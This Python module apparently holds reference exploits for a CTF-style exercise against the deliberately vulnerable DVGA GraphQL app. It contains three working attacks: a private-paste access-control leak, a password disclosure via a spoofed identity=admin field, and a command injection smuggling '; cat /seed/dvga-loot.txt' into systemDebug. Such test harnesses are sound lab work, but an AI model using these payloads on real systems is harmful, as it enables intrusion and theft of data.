"""Reference exploits for dvga (M2.6-style): one per objective, each reaching a distinct store through
a distinct weakness so no single capture returns more than one flag. Proofs of reachability, not red's
playbook. Each function is called with an httpx client whose base_url is the gate."""

from __future__ import annotations

import re
from typing import Any

_FLAG = re.compile(r"PB\{[A-Za-z0-9_-]+\}")


def _first_flag(text: str) -> str | None:
    match = _FLAG.search(text or "")
    return match.group(0) if match else None


def _private_paste(client: Any) -> str | None:
    # Broken access control: pastes(public:false) returns every private paste to any caller.
    response = client.post("/graphql", json={"query": "{ pastes(public: false) { title content } }"})
    response.raise_for_status()
    for paste in (response.json().get("data") or {}).get("pastes") or []:
        flag = _first_flag(paste.get("content") or "")
        if flag:
            return flag
    return None


def _user_password(client: Any) -> str | None:
    # Broken authorization: the server returns real passwords when the request JSON carries a
    # client-controlled identity=admin field (DVGA UserObject.resolve_password).
    response = client.post(
        "/graphql", json={"query": "{ users { username password } }", "identity": "admin"}
    )
    response.raise_for_status()
    for user in (response.json().get("data") or {}).get("users") or []:
        flag = _first_flag(user.get("password") or "")
        if flag:
            return flag
    return None


def _command_injection(client: Any) -> str | None:
    # OS command injection: systemDebug runs 'ps ' + arg unsanitised in the default mode. The ps
    # output is suppressed so the response body is just the seeded loot file's contents.
    arg = ">/dev/null 2>&1; cat /seed/dvga-loot.txt"
    query = '{ systemDebug(arg: "' + arg + '") }'
    response = client.post("/graphql", json={"query": query})
    response.raise_for_status()
    return _first_flag((response.json().get("data") or {}).get("systemDebug") or "")


CAPTURES = {
    "private-paste-leak": _private_paste,
    "user-password-disclosure": _user_password,
    "command-injection-loot": _command_injection,
}
